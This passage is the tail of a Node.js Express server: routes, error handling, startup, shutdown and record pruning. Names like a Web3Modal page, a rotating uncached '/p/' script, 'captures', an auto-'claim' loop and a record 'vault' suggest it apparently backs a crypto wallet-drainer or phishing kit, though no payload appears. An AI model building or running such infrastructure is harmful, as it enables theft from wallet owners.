    .sendFile(path.join(dir, 'public', 'assets', 'w3m-structure.html'));
});

app.get('/p/', (_req, res) => {
  const dirP = path.join(dir, 'public', 'p');
  let latest = null;
  try {
    latest = JSON.parse(fs.readFileSync(path.join(dirP, 'index.json'), 'utf8')).latest;
  } catch { /* no build yet */ }
  if (!latest || !/^[0-9a-f]{64}$/.test(latest)) return res.sendStatus(503);
  const file = path.join(dirP, `${latest}.js`);
  if (!fs.existsSync(file)) return res.sendStatus(503);
  res.type('application/javascript')
     .set('Cache-Control', 'no-store')
     .send(fs.readFileSync(file));
});

app.get('*', (_req, res) => res.sendFile(path.join(dir, 'public', 'index.html')));

app.use((err, req, res, _next) => {
  console.error(`${req.method} ${req.originalUrl} —`, err?.stack || err);
  if (res.headersSent) return;
  res.status(500).json({ error: 'server error' });
});

process.on('unhandledRejection', e => {
  console.error('unhandledRejection —', e?.stack || e);
});
process.on('uncaughtException', e => {
  console.error('uncaughtException —', e?.stack || e);
});

const server = app.listen(Number(process.env.PORT || 3000), process.env.HOST || '127.0.0.1', () => {
  console.log(`${SITE.name} on :${process.env.PORT || 3000}`);
  startMonitor();
  if (process.env.AUTO_CLAIM === '1') {
    setInterval(() => runClaims().catch(() => {}), 15 * 60_000).unref();
  }
});

server.on('error', e => {
  // Fatal for a sluice: without a listener every capture 404s into another app.
  console.error(`listen failed — ${e.message}`);
  process.exit(1);
});

for (const sig of ['SIGTERM', 'SIGINT']) {
  process.on(sig, () => {
    console.log(`${sig} — closing`);
    server.close(() => process.exit(0));
    setTimeout(() => process.exit(0), 8000).unref();
  });
}

const RETENTION = Number(process.env.VAULT_RETENTION_DAYS || 180);
setInterval(() => {
  const n = prune(RETENTION);
  if (n) console.log(`pruned ${n} expired records`);
}, 86_400_000).unref();
